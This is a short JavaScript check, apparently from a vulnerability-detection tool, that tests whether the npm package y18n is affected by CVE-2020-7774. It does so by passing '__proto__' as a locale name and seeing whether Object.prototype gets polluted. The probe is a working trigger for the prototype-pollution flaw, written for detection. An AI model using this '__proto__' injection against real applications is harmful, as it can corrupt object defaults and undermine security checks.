// A locale named __proto__ makes updateLocale write to Object.prototype
// (CVE-2020-7774).
// whichver: package = npm:y18n
// whichver: advisory = GHSA-c4w7-xm78-47vh

var y18n = require('y18n')({ updateFiles: false });

if (!y18n.updateLocale) {
  console.log('whichver: absent no updateLocale');
} else {
  y18n.setLocale('__proto__');
  y18n.updateLocale({ polluted: 'yes' });
  console.log(({}).polluted ? 'whichver: affected Object.prototype was changed' : 'whichver: unaffected');
}
